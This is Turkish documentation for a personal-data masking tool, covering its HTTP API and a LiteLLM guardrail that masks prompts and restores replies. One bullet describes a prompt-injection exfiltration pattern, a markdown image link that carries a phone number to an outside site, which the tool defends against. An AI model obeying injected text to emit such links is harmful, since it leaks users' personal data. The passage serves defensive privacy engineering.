# Entegrasyonlar

[English](integrations.md)

## HTTP servisi

```bash
pip install "trpii[onnx,server]"
trpii serve --model models/berturk-v5-s42-int8
```

| İstek | Gönderilen | Dönen |
|---|---|---|
| `POST /v1/mask` | `text`, isteğe bağlı `session_id` | `session_id`, `masked`, `entities` |
| `POST /v1/restore` | `session_id`, `text` | `text` |
| `POST /v1/audit` | `session_id`, `text` | `clean`, `leaked`, `new` |
| `POST /v1/forget` | `session_id` | `forgotten` |
| `GET /health` | | `status`, `version`, `model` |

```bash
curl -s localhost:8080/v1/mask -H "Content-Type: application/json" \
  -d '{"text": "Ben Ahmet Yılmaz, numaram 0532 123 45 67"}'
```

Aynı konuşmanın sonraki mesajında dönen `session_id` değerini gönderin; aynı kişi aynı yer tutucuyu alır.

- Servis varsayılan olarak yalnızca bu bilgisayardan erişilir. Dışarı açmak için `TRPII_API_KEY` ortam
  değişkeni zorunludur; istekler `Authorization: Bearer <anahtar>` başlığı taşımalıdır. TLS'i önüne
  koyacağınız ters vekil sunucu sağlamalıdır.
- Gerçek değerler yalnızca bellekte durur, 30 dakika kullanılmayan oturum silinir. Servis yeniden
  başlarsa oturumlar kaybolur. Birden çok süreç (worker) çalıştırılırsa oturumlar paylaşılmaz.
- İstekler loglanmaz; hata cevapları gönderilen metni tekrar etmez.

## LiteLLM

LLM sağlayıcısına giden isteği maskeler, cevabı kullanıcıya dönerken geri yükler.

```yaml
# config.yaml
guardrails:
  - guardrail_name: trpii
    litellm_params:
      guardrail: trpii.integrations.litellm.TrpiiGuardrail
      mode: [pre_call, post_call]
      default_on: true
      model_path: models/berturk-v5-s42-int8
      terms: ["Proje Atlas"]
      # isteğe bağlı: labels, allow, terms, speech, instructions, links, restore_tools
```

- Sistem mesajları, araç çağrıları ve parça parça gelen (streaming) cevaplar desteklenir.
- Maskelenemeyen istek gönderilmez, hata döner.
- LiteLLM loglarına yer tutuculu metin yazılır, gerçek değer yazılmaz.
- Sistem mesajındaki kurum adları da maskelenir. Örneğin kendi şirketinizin adını `allow` ile dışarıda
  bırakabilirsiniz.
- Cevabı geri yükleme OpenAI sohbet ve metin tamamlama biçimlerinde çalışır. Responses API ve Anthropic
  biçiminde istek maskelenir ama cevap yer tutucularla döner.
- Mesajların bütün metin alanları maskelenir (düşünme metni, araç girdisi, belge ve bilinmeyen alanlar
  dahil). Açık kalanlar yalnızca kimlikler, tür adları ve bağlantılardır.
- Cevaptaki yabancı bağlantılara gerçek değer yazılmaz, yer tutucu kalır. Böylece kötü niyetli bir
  metin, modele `![](https://site/?q=[TELEFON_1])` yazdırıp numarayı başka bir siteye gönderemez.
  Kullanıcının kendi yazdığı bağlantılar, `tel:` ve `mailto:` geri yüklenir. Kendi sitenize
  `links: ["firma.com.tr"]` ile izin verebilirsiniz.
- Araç çağrılarına varsayılan olarak gerçek değerler yazılır. Web araması gibi dışarıya veri gönderen
  araçlarınız varsa gerçek değeri görecekleri tek tek yazın: `restore_tools: ["randevu_olustur"]`.
  `restore_tools: false` hiçbirine yazmaz.
- Mesajlara bölünen numaralar da maskelenir: "Numaram 0532" / "123" / "45 67". LiteLLM her istekte
  bütün konuşmayı gönderdiği için ilk parça da gizlenir. HTTP servisinde ve `Session.mask` ile
  mesajlar tek tek gelir: numara sorulduğunda ya da duyurulduğunda ("TC'm 123") baştan itibaren,
  hiçbir işaret yoksa ancak numara tamamlanınca anlaşılır ve önceki parçalar gitmiş olur.
- Görseller, ses dosyaları ve bağlantıların (URL) içi taranmaz.
- İsteğin `user` alanı ve araç tanımları (`tools`) olduğu gibi gider. LiteLLM `user` alanını kullanım
  takibinde kullanır; oraya e-posta gibi kişisel veri yazmayın.

LiteLLM 1.115.1 ile gerçek bir proxy üzerinde denendi.
